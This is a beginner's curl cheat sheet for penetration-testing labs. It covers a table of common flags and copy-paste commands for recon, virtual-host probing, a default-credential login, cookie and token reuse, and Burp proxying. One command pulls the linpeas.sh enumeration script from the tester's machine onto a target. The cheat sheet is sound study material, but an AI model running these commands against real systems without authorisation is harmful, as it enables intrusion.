# cURL Cheat Sheet (Easy Notes)

A simple guide to the most useful `curl` flags and daily pentesting commands.

---

## 1. Most Important Flags

| Flag | Full Form | Simple Meaning |
| :--- | :--- | :--- |
| `-k` | `--insecure` | Ignores SSL/HTTPS certificate errors (very useful in HTB labs). |
| `-i` | `--include` | Shows both **headers** and the **webpage content**. |
| `-I` | `--head` | Shows **only headers** (fast check, does not download the page). |
| `-L` | `--location` | Automatically follows redirects (example: `index.php` -> `login.php`). |
| `-s` | `--silent` | Hides the loading bar and errors (best when using `grep`). |
| `-v` | `--verbose` | Shows full connection details (good for debugging). |
| `-X` | `--request` | Changes the HTTP method (`POST`, `PUT`, `DELETE`). |
| `-d` | `--data` | Sends data in a `POST` request (used for logins, forms, APIs). |
| `-H` | `--header` | Adds a custom header (like `Authorization` token or `Host`). |
| `-c` | `--cookie-jar` | Saves cookies to a file. |
| `-b` | `--cookie` | Sends saved cookies with your request. |
| `-O` | `--remote-name` | Downloads a file and keeps its original name. |
| `-o` | `--output` | Downloads a file and saves it with your custom name. |
| `-x` | `--proxy` | Sends the request through a proxy like Burp Suite. |

---

## 2. Daily Pentesting Commands (Copy-Paste Ready)

### 1. Quick Website Check (Headers + Redirects)
Check server info, cookies, and where the page redirects.
```bash
curl -k -i -L https://<TARGET_IP>
```

### 2. Find Software Version or Hidden Words
Hide the loading bar and search the HTML source code.
```bash
curl -k -L -s https://<TARGET_IP> | grep -i -E "version|rconfig|admin"
```

### 3. Check Virtual Hosts (Hidden Sites)
Test if the same IP hosts another website without editing `/etc/hosts`.
```bash
curl -k -s -H "Host: admin.target.htb" http://<TARGET_IP>
```

### 4. Download Files / Scripts to Target
Bring tools (like `linpeas.sh`) from your Kali machine to the target.
```bash
curl -k -O http://<YOUR_IP>/linpeas.sh
```

### 5. Send a Login Request (POST) & Save Cookie
Test a login form and save the session cookie in `cookies.txt`.
```bash
curl -k -i -X POST https://<TARGET_IP>/login.php -d "user=admin&pass=admin" -c cookies.txt
```

### 6. Open a Page Using a Saved Cookie or Token
Access logged-in pages or APIs.
```bash
# Using a saved cookie file
curl -k -s -b cookies.txt https://<TARGET_IP>/dashboard.php

# Using a JWT / API token
curl -k -s -H "Authorization: Bearer <TOKEN>" https://<TARGET_IP>/api/users
```

### 7. Send Request Through Burp Suite
Debug an error or catch the request inside Burp Suite.
```bash
curl -k -v -x [http://127.0.0.1:8080](http://127.0.0.1:8080) https://<TARGET_IP>/api/test
```

---

## Quick Rule to Remember
* **For quick checks:** `curl -k -i -L <URL>`
* **For searching with `grep`:** `curl -k -s -L <URL>`
